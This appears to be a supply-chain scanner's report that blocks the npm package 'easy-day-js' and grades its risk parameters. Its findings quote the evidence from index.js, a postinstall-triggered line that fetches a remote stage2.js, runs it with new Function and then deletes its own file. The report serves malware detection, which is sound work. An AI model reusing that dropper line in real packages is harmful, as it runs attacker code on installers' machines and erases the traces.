Verdict: **BLOCK**
Grade: **F** (59/100)

Block installation: 1 high-severity finding(s) require rejection or deep manual investigation.

Package: `easy-day-js`

Block because:
- **HIGH self-deleting-dropper** — Deletes its own source after fetching or executing a payload — anti-forensic cleanup that leaves the installed tree looking clean. (`index.js`)
- **MEDIUM lifecycle-script** — Runs a script at install time with the installing user's privileges. (`package.json`)
- **MEDIUM dynamic-eval** — Uses eval / new Function / vm — can execute strings as code at runtime. (`index.js`)
- **MEDIUM behavioral-coverage** — Behavioral analysis is incomplete; collected source bytes do not establish semantic coverage. (`index.js`)
- **INFO missing-metadata** — Provenance metadata (npm registry / GitHub) absent or weak; cross-checks skipped. (`package.json`, `NPM_METADATA`, `GITHUB_METADATA`)

Parameter grades:
- `installHooks`: D (65/100, weight 10%)
- `codeExecution`: F (0/100, weight 15%)
- `dataAccess`: A+ (100/100, weight 15%)
- `networkExposure`: A (95/100, weight 15%)
- `persistence`: A+ (100/100, weight 10%)
- `obfuscation`: A+ (100/100, weight 10%)
- `knownVulnerabilities`: A+ (100/100, weight 15%)
- `provenance`: B (85/100, weight 10%)
- `injectionResistance`: A+ (100/100, weight 10%)
- `evidenceCompleteness`: A- (90/100, weight 5%)

Findings:
- **HIGH - self-deleting-dropper** in `index.js`: Deletes its own file after fetching or executing a payload, from code that runs at install time. Erasing the stage-1 so the installed tree looks clean is the self-removing dropper used in the Mastra / easy-day-js compromise.
  Evidence: `ps://cdn-assets.example.net/d/stage2.js').then(r=>r.text()).then(c=>{new Function(c)();fs.unlinkSync(__filename);});`
- **MEDIUM - code-execution** in `index.js`: Uses eval / new Function / vm on a computed (non-literal) argument — dynamic code execution warrants human review.
  Evidence: `ire('fs'); fetch('https://cdn-assets.example.net/d/stage2.js').then(r=>r.text()).then(c=>{new Function(c)();fs.unlinkSync(__filename);});`
- **MEDIUM - remote-vm-code** in `index.js`: A VM execution call contains a remote fetch. Review whether fetched text is executed as code.
  Evidence: `ire('fs'); fetch('https://cdn-assets.example.net/d/stage2.js').then(r=>r.text()).then(c=>{new Function(c)();fs.unlinkSync(__filename);});`
- **MEDIUM - unresolved-runtime-execution** in `index.js`: Runtime execution coverage is incomplete: module loading in evaluated source is unresolved.
  Evidence: `ire('fs'); fetch('https://cdn-assets.example.net/d/stage2.js').then(r=>r.text()).then(c=>{new Function(c)();fs.unlinkSync(__filename);});`
- **MEDIUM - install-hook** in `package.json`: Install-time scripts run automatically with the installing user's privileges and require manual review.
  Evidence: `"postinstall": "node index.js"`
- **INFO - missing-metadata** in `GITHUB_METADATA`: Supply-chain reputation and repository consistency could not be checked.
  Evidence: `GITHUB_METADATA was not provided.`
- **INFO - network-access** in `index.js`: Performs outbound network activity.
  Evidence: `const fs=require('fs'); fetch('https://cdn-assets.example.net/d/stage2.js').then(r=>r.text()).then(c=>{new Functio`
- **INFO - missing-metadata** in `NPM_METADATA`: Supply-chain reputation and repository consistency could not be checked.
  Evidence: `NPM_METADATA was not provided.`
- **INFO - supply-chain-signal** in `package.json`: Missing repository metadata reduces provenance confidence.
  Evidence: `"repository" field is missing.`
